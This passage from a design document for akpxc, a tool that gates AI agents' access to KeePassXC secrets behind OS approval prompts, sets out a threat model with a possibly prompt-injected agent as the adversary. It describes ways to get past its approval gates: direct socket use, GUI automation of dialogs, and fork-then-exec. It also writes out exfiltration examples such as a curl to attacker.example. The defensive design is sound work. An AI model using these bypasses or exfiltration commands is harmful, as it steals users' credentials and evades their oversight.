Assets: entry fields in KeePassXC. Actor of concern: the AI agent, possibly under prompt injection, running as the same OS user, with shell access, possibly with screen-reading or GUI-automation tools.

### 8.2 Two independent gates

| Gate | Protects against |
|---|---|
| Our OS-verification prompt (§7) | An agent that uses `akpxc` normally but would click "Allow" via GUI automation. It also gives the user full context (agent, fields, env names, TTL) |
| KeePassXC access dialog | An agent that bypasses `akpxc` and speaks the browser protocol directly (the association data is readable by the same user; §4.3) |

To steal a secret silently, an agent must bypass **both**: talk to the KeePassXC socket directly **and** automate KeePassXC's Qt dialog through accessibility APIs.

**Important:** ticking "Remember" in KeePassXC for an entry, or enabling "Always allow access", removes the hard gate for that entry (or for all entries). What remains is our prompt, which a hostile agent can bypass (§4.2). `akpxc setup` prints a reminder to keep "Always allow access" off (it cannot detect it); the docs explain the trade-off for "Remember".

**Why two prompts per secret instead of one:** neither gate alone covers both bypasses. A future upstream change (§13) could merge them.

### 8.3 What `akpxc` protects against

- Secrets appearing in the model context, transcripts, and logs through normal use.
- Accidental disclosure through verbose tool output (§6.6).
- An agent silently widening its access (more fields, other entries, longer TTL): each needs a new approval.
- Leftover access after the task: TTL, `unenv`, and session end.

### 8.4 What it does not protect against

- **Deliberate exfiltration by a compromised agent through an approved command.** For example: `akpxc sh -c 'echo "$X" | rev'`, `akpxc curl -d '{{X}}' https://attacker.example`, or writing the value to a file and reading it later without `akpxc`. Once a secret is handed to a process the agent controls, it can leave. 1Password's runtime injection has the same limit. Mitigation: approve only what is needed, keep TTLs short, read the reason.
- TOTP codes via `get-totp` by a client that bypasses `akpxc` (§4.3).
- Search metadata (titles, URLs, UUIDs) via direct `get-database-entries` once the user has enabled that setting.
- Root, or malware with the user's privileges outside the agent.
- Secrets lingering in process memory (Go GC, swap). We minimise lifetime and zero buffers where possible.
- A process that connects to the daemon, forks, and then execs `akpxc`. The `secrets` request is answered only when the caller's executable is `akpxc`, but that is checked at request time, so such a process can still receive its own session's approved secrets. This is within the accepted risk of the first bullet: an agent can run `akpxc sh -c …` itself. A later macOS hardening is to check the peer's `LOCAL_PEERTOKEN` pidversion.

## 9. Storage

| Data | Location | Why |
|---|---|---|
| Association (client ID key pair, database ID) | OS credential store via one library: macOS Keychain, Linux Secret Service, Windows Credential Manager. Fallback on Linux without Secret Service: `$XDG_CONFIG_HOME/agent-keepassxc/association.json`, mode `0600` | Hardening only; per §4.3 it is not a strong secret. With go-keyring the macOS Keychain item is created via `/usr/bin/security`, so any process of the same user can read it without a prompt; this is acceptable because the association is not a strong secret (§4.3). go-keyring's ~4 KiB value limit bounds the number of stored associations (about 8) |
| Secrets, grants | Daemon memory | Never on disk |
| Admin config | `/etc/agent-keepassxc/config.toml`, `%ProgramData%\…` | Must be outside the agent's write access (§7.3) |
| User config (non-security preferences only, e.g. output format) | `os.UserConfigDir()/agent-keepassxc/config.toml` | Nothing security-relevant may live here |

## 10. Implementation

### 10.1 Language: Go

| Criterion | Go | Rust | TypeScript/Bun |
|---|---|---|---|
| Single static binary, easy cross-compile | Yes | Yes | ~50 MB bundle |
| Startup time (runs before every command) | ~5 ms | ~5 ms | 50–100 ms |
| NaCl box | `golang.org/x/crypto/nacl/box` (official extension) | `crypto_box` | `tweetnacl` |
| Contributor barrier | Low | Higher | Low |

Go wins on the combination of single binary, fast startup, official crypto, and an approachable codebase for security review.

### 10.2 Repository layout

```
cmd/akpxc/            main: argument parsing, dispatch
internal/kpxc/        browser-protocol client (NaCl, messages, association)
internal/transport/   socket (unix) / named pipe (windows) dialers
internal/daemon/      IPC server, session table, expiry, serialization
internal/config/      admin config, association store
internal/setup/       guided setup, service install
internal/session/     peer credentials + process-tree walk (per OS)
internal/approve/     approve_darwin.go (cgo, LocalAuthentication), locales/ (prompt text per language),
                      approve_linux.go (pkcheck), approve_windows.go (WinRT)
internal/redact/      streaming multi-pattern redactor
internal/run/         child process: env, placeholders, pipes, signals
docs/                 design.md, agent-guide.md (embedded), release.md, img/ (README screenshots)
Formula/              Homebrew formula (generated by scripts/formula.sh)
scripts/              release build (tarballs, .deb/.rpm, checksums), formula, local Homebrew install
site/                 homepage (static, planned)
```

OS-specific code lives **only** in files with build tags or `_<os>.go` suffixes inside `internal/session`, `internal/approve`, `internal/transport`, `internal/config` (admin config ownership check), `internal/setup` (service install), `internal/daemon` (process spawn, daemon lock, socket-dir ownership), `internal/run` (signals, fd hygiene). Everything else is portable.

### 10.3 Dependencies

Keep the list short and reviewed; every new dependency needs a reason in the PR.

- `golang.org/x/crypto` (NaCl box), `golang.org/x/sys` (peer credentials, Windows APIs)
- One keyring library covering all three OSes (e.g. `github.com/zalando/go-keyring`)
- One TOML parser for config
- Windows only: a WinRT binding for `UserConsentVerifier`
- Stdlib for CLI parsing (`flag`), JSON, IPC

### 10.4 Testing

- Unit tests for redaction (including fuzzing with split boundaries and all encodings), placeholder substitution, TTL expiry, and session isolation.
- A **fake KeePassXC server** implementing the browser protocol in tests, so CI never needs a real database.
- Approval is an interface; tests use a fake. Real prompts are tested manually per tier-1 platform before each release (checklist in `docs/release.md`).
- Integration test against real KeePassXC 2.8.x with a throwaway database in CI (Linux, headless KeePassXC with `--minimized` and an `xvfb` display) when feasible.

### 10.5 Distribution

- Today: pushing a tag `v*` runs `.github/workflows/release.yml` on a macOS runner (cgo). It builds `darwin/arm64`, `darwin/amd64`, `linux/arm64`, and `linux/amd64` (static, no cgo) with `scripts/build-release.sh`, packages the Linux binaries as `.deb` and `.rpm` (nfpm, pinned in the script, installs `/usr/bin/akpxc`), writes `checksums.txt`, attests build provenance for every file (`actions/attest-build-provenance`, checked with `gh attestation verify`), publishes them as a GitHub release, and regenerates `Formula/akpxc.rb` (`scripts/formula.sh`) on `master`. The repository is its own Homebrew tap: `brew tap derN3rd/akpxc https://github.com/derN3rd/agent-keepassxc`. `scripts/brew-local.sh` installs the current checkout through a local tap (`akpxc/local`) without GitHub. The formula serves macOS and Linux (Homebrew on Linux); Linux users without Homebrew install the `.deb` or `.rpm`, or unpack the tarball. The packages do not ship the polkit policy: it names the user (§7.2), so it stays a `sudo tee` step that `akpxc setup` prints. They recommend polkit and run no install scripts. Binaries are only ad-hoc signed by the Go linker; Developer ID signing and notarization come later.
- `akpxc setup` writes Homebrew's version-independent `opt` path (`<prefix>/opt/akpxc/bin/akpxc`) into the LaunchAgent or systemd unit when it runs from a Cellar path and the `opt` link points to the same binary. After `brew upgrade` or a package update the daemon restarts itself on the new binary (§5.1.1). With go-keyring the item is created via `/usr/bin/security` and readable by any process of the same user without a prompt; acceptable per §4.3 (see §9).
- Later: `go install`, `.deb`/`.rpm`, and a Scoop manifest for Windows (tier 2). Packages cannot ship the polkit policy, because it names the user (D34).

## 11. Documentation and homepage

| Audience | Where | Source |
|---|---|---|
| Agents | `akpxc` (no args), `site/agents/` page, `site/llms.txt` | `docs/agent-guide.md` (single source, embedded in the binary and copied to the site at build) |
| Users | `README.md`, homepage | Hand-written |
| Maintainers | `AGENTS.md`, this document, `SECURITY.md`, `docs/release.md` | Hand-written |

Homepage (planned): static site on GitHub Pages from `site/`, no framework. Pages: landing (what, why, install, 30-second demo), agents (the agent guide), security (threat model in plain words), setup (KeePassXC settings with screenshots). The visual design is chosen later from mockups.

## 12. Decisions log

| # | Decision | Why |
|---|---|---|
| D1 | Browser protocol, not KDBX or `keepassxc-cli` | Secret release is enforced by KeePassXC, outside the agent's reach (§4.2) |
| D2 | Go | Single binary, fast startup, official NaCl (§10.1) |
| D3 | Per-user daemon, memory only | Secrets must survive between calls but never touch disk (§5.1) |
| D3a | Daemon runs as a login user service, on-demand start only as fallback | Works with sandboxed agents (one socket to allow); the agent cannot control the daemon's environment (§5.1.1) |
| D4 | Session = agent process from peer credentials | Unforgeable, and clears automatically when the agent exits (§5.2) |
| D5 | Search via 5-minute grant | Metadata only; per-search prompts cause approval fatigue (§6.2) |
| D6 | Field-level requests shown in our prompt | KeePassXC approves whole entries; the user must see and limit fields (§6.3) |
| D7 | `{{NAME}}` placeholders plus env vars | `$NAME` is expanded by the agent's shell before `akpxc` runs (§6.4) |
| D8 | TTL default 5 min, absolute, plus `unenv` | Safety net plus explicit cleanup (§6.5) |
| D9 | OS user verification as the approval UI | The only UI an agent cannot click; prompts contain no secrets (§7.2) |
| D10 | Keep the KeePassXC dialog as a second gate | Covers agents that bypass `akpxc` (§8.2) |
| D11 | Dangerous switch only in the admin-owned config | An env var would let the agent disable approvals itself (§7.3) |
| D12 | Deny when no prompt can be shown | The terminal belongs to the agent (§7.2) |
| D13 | Read-only | Smaller attack surface (§2) |
| D14 | English everywhere (except the approval prompt text, D33) | Open-source audience; one language for code, docs, and output |
| D15 | TOTP values expire with the code, not the TTL | KeePassXC exposes only the current code; re-fetching would re-prompt and reload the whole entry (§6.3) |
| D16 | No Windows release binaries before the Windows Hello prompt | Without a prompt every request is denied (§3) |
| D17 | Prompt shows title and URL for UUID references, not the group | The group is only known after secrets are released (§6.3) |
| D18 | No Yes/No approval mode; Touch ID with password fallback | A button can be clicked by GUI-automation agents (§7.2) |
| D19 | `setup` adds database connections instead of switching | The protocol supports several associations; no re-setup when switching tabs (§6.7) |
| D20 | Redact the union of all matches, not the longest match at each position | A greedy scan leaks the tail of a secret that overlaps an earlier, shorter one (`ab` then `bcdef` in `abcdef`) (§6.6) |
| D21 | Prompt copy is phrased to follow macOS's "<app> is trying to" prefix | macOS prepends it to the reason (§7.2) |
| D22 | Prompt text capped at 400 characters and about 20 wrapped lines (~26 characters per line estimate); longer requests are rejected, not truncated | macOS cuts the prompt after ~22 wrapped lines (measured), hiding items, TTL, and reason (§7.2) |
| D23 | Prompt layout chosen by the maintainer from real macOS renderings (grouped entries, 'field as NAME') | Easier to scan than one dense line per entry; the reason sits apart from what is requested (§6.3) |
| D24 | Daemon checks the peer's uid, rejects peers started after accept (PID reuse), and releases secrets only to its own executable | Other users get no answer; a reused PID cannot borrow a session; only `akpxc` run mode receives values (§5.2, §8.4) |
| D25 | One daemon per user via `flock` on `daemon.lock` next to the socket; only the lock holder removes a stale socket | Two daemons starting together (fallback race) cannot unlink each other's socket (§5.1.1) |
| D26 | `setup` runs `db add` before `check` | The final check then reflects the new connection (§6.7) |
| D27 | Search setting is optional; setup reports it as a warning, not a failure (superseded by D39) | It exposes entry metadata to any connected client; paths work without it (§6.2, §6.7) |
| D28 | Path refs verified: refs with `keepassxc:`, `by-path/` or `by-uuid/` and paths over 60 characters are rejected; the entry KeePassXC returns must match the ref (UUID, or title and group name) | KeePassXC matches `by-path/` as a suffix, so a padded ref would fetch an entry other than the one the prompt names (§4.3, §6.3) |
| D29 | KeePassXC readiness is checked before the approval prompt (`test-associate` for `env`, `get-database-entries` for `search`) | The user should not approve a request that then fails because KeePassXC is locked or searching is off (§6.2, §6.3) |
| D30 | The daemon reads the caller's cwd itself; non-ASCII characters count as two columns in the line estimate (narrowed by D33) | A cwd sent in the request is whatever the client writes, and wide characters wrapped to more lines than estimated, pushing the TTL and reason out of the prompt (§5.2, §7.2) |
| D31 | No fallback daemon while the LaunchAgent is installed; setup stops a running fallback before loading the service | The first call after install raced launchd's daemon and started a fallback with a misleading warning (§5.1.1) |
| D32 | Homebrew tap in this repository, prebuilt macOS binaries from GitHub Actions; LaunchAgent uses Homebrew's `opt` path | One repository to maintain; the `opt` path survives `brew upgrade` (§10.5) |
| D33 | Approval prompt text in the user's first preferred macOS language (14 languages besides English, `internal/approve/locales/`), else English. Translations are generated by the `translate-prompts` skill, record the `en.json` they came from, and must keep every verb of `en.json`; a locale that does not is dropped at load. The daemon reads the language once at start; the request carries none. Only Latin, Cyrillic, Greek, and Devanagari count as one column | macOS writes its part of the prompt in the system language, so English text after a German "„akpxc“ möchte" was ungrammatical, and users approve best what they can read. The agent cannot pick the language: it is not part of the request. Changing the user's language preferences changes macOS's own text too, so it shows no less of the request. Counting every non-ASCII character as two columns made Cyrillic and Hindi prompts look twice as long as they are |
| D34 | Linux prompt: polkit with one `auth_self` action per user (`io.github.agentkeepassxc.approve.u<uid>`, the user as its only owner); the request text goes in the `polkit.message` detail; `akpxc setup polkit` prints the policy for the user to install with `sudo tee` | polkit takes details only from root or action owners, so a static packaged policy would show only a generic message without the request. One action per user needs no merging of owners, which raced with `tee` truncating the file. Piping keeps root to `tee`, and the user sees the file. Without the policy, requests are denied (§7.2) |
| D35 | The systemd user unit starts the daemon through `env -i` with HOME, a fixed PATH, and the locale found at install; output goes to `null` | The user manager's environment is writable by any process of the user (`systemctl --user set-environment`); same clean environment as the LaunchAgent; nothing in the journal (§5.1.1) |
| D36 | On Linux the daemon compares a peer's start time with `btime` plus `CLOCK_BOOTTIME`, not `time.Now()` | `/proc` start times have whole-second `btime` precision; against wall time a process started up to a second after accept looked older, so a reused PID could pass (§5.2) |
| D37 | Linux `.deb` and `.rpm` built with nfpm inside `build-release.sh`; `checksums.txt` and a GitHub build provenance attestation for every release file | The common way to ship a CLI on Linux without running an apt or dnf repository; nfpm keeps the existing scripts (GoReleaser would replace them); the attestation lets users check that GitHub Actions built a file from this repository (§10.5) |
| D38 | The daemon exits when the file at its start path changes, and its service starts the new binary; the client waits up to 3 s for that | Otherwise the old daemon keeps running after `brew upgrade` or a package update, and every call fails the client check (exit 4) until the user runs `akpxc setup service install`. Homebrew's `post_install` runs in a sandbox that cannot reach the LaunchAgent, and package scripts must not touch user sessions. Exiting is safe: secrets are zeroed, and any process of the user can already stop the daemon |
| D39 | Before every `get-logins` the daemon checks `get-database-entries` and refuses a ref unless every entry it may select has a URL; entry listing is therefore required for `env`, and `setup check` fails without it. An entry without URL is denied before the prompt for a UUID ref or with a search grant, otherwise after approval; the error links keepassxreboot/keepassxc#13865 | KeePassXC 2.8 (Qt 6) crashes with SIGSEGV when `get-logins` returns an entry without a URL (§4.3); users lost KeePassXC, and could lose unsaved changes, right after clicking Allow. Only the entry list tells whether an entry has a URL. Checking before the prompt would let an agent probe titles without a grant. Drop the check for KeePassXC versions that ship the upstream fix (keepassxreboot/keepassxc#13865, PR #13887) |

## 13. Open items and future work

- **Spike results (2026-11-30)** (KeePassXC 2.8.0, macOS 27.2, Apple Silicon, throwaway database):
  - P1: socket framing is raw JSON; error replies are unencrypted with no nonce (§4.3).
  - P2: `get-database-entries` and `get-logins` need `associate`/`test-associate` on the same connection (error 8 otherwise).
  - P3: `get-database-entries` is off by default (error 19); the setting has a different label in 2.8.0 (§4.3).
  - P4: `associate` shows KeePassXC's dialog; `id` is the name the user typed.
  - P5: `get-logins` returns only `KPH: ` attributes, as a list of single-key objects; `totp` is the current code.
  - P6: `by-uuid/<32hex>` and `by-path/Group/Title` each select exactly one entry; titles may contain `: `.
  - P7: Deny gives success with `count: 0`; an unknown UUID gives error 15.
  - P8: locked database gives error 1 at once; only the outer `triggerUnlock` shows the unlock window, without waiting.
  - L1: LocalAuthentication works from an unbundled CLI binary and from a LaunchAgent (the plist needs `RunAtLoad`); without Touch ID macOS falls back to the login password; the full reason is shown; Cancel gives `LAErrorUserCancel`.
  - A1: Claude Code runs from a versioned executable, so detection matches `argv[0]` (§5.2); Codex runs as native `codex`; the GUI app above the agent is the host app of Claude Code.
- **Linux results (2026-12-03)** (Ubuntu 26.04 arm64 VM, GNOME 50 on Wayland, polkit 127, KeePassXC 2.8.0 Flatpak, throwaway database):
  - polkit rejects `--detail` from a caller that is not an action owner ("Only trusted callers …"). With the owner annotation, GNOME shows `polkit.message` as the dialog text, line breaks included.
  - `pkcheck` run by the systemd user service shows GNOME's dialog (display-session fallback), also when the agent calls `akpxc` over SSH. Password: exit 0. Cancel or Escape: exit 3. Run from an SSH session itself: exit 1, no dialog.
  - Killing `pkcheck` closes the dialog; the daemon's 60-second timeout gives exit 5 with no dialog left. A missing policy, or one without the owner annotation, gives exit 4 and no dialog.
  - polkitd picks up a new policy file at once. The service starts at login and its daemon has only `HOME`, `PATH`, and `LANG`.
  - The Flatpak socket is `$XDG_RUNTIME_DIR/app/org.keepassxc.KeePassXC/…`; `setup`, `search`, and a denied `env` work.
  - GNOME Keyring must be unlocked; after an automatic login it is not, and `setup db add` fails with the keyring error.
  - KeePassXC 2.8.0 (Flatpak) crashed with SIGSEGV after "Allow Selected" in its access dialog; "Deny All" works. Explained on 2026-12-04: the test entries had no URL, which crashes KeePassXC 2.8 (§4.3, D39). After adding a URL to an entry, an approved `env` with "Allow Selected" works; an entry without URL now fails with exit 1 and KeePassXC keeps running. Ubuntu's KeePassXC 2.7.10 crashing at startup in the same VM is a separate problem.
- **Still unverified:** behaviour with several open databases (`searchInAllDatabases`); the Codex sandbox setting that allows a Unix socket.
- **Upstream crash fix:** keepassxreboot/keepassxc#13865 (entries without a URL), fix in PR #13887, milestone 2.8.1. Once a release ships it, skip the URL check for that version and later (D39).
- **Upstream proposal to KeePassXC:** a request that returns selected fields (including any custom attribute, not only `KPH: `) and shows the requested field names in KeePassXC's own dialog. This would merge both gates into one prompt (§8.2). Also report the `get-totp` access-check gap.
- Per-secret command allowlists (e.g. `GH_TOKEN` only for `curl` to `api.github.com`).
- Linux Secret Service backend (option D) for users without KeePassXC browser integration.
- License: MIT (maintainer's call; KeePassXC is GPL, but we only speak its protocol and link none of its code).
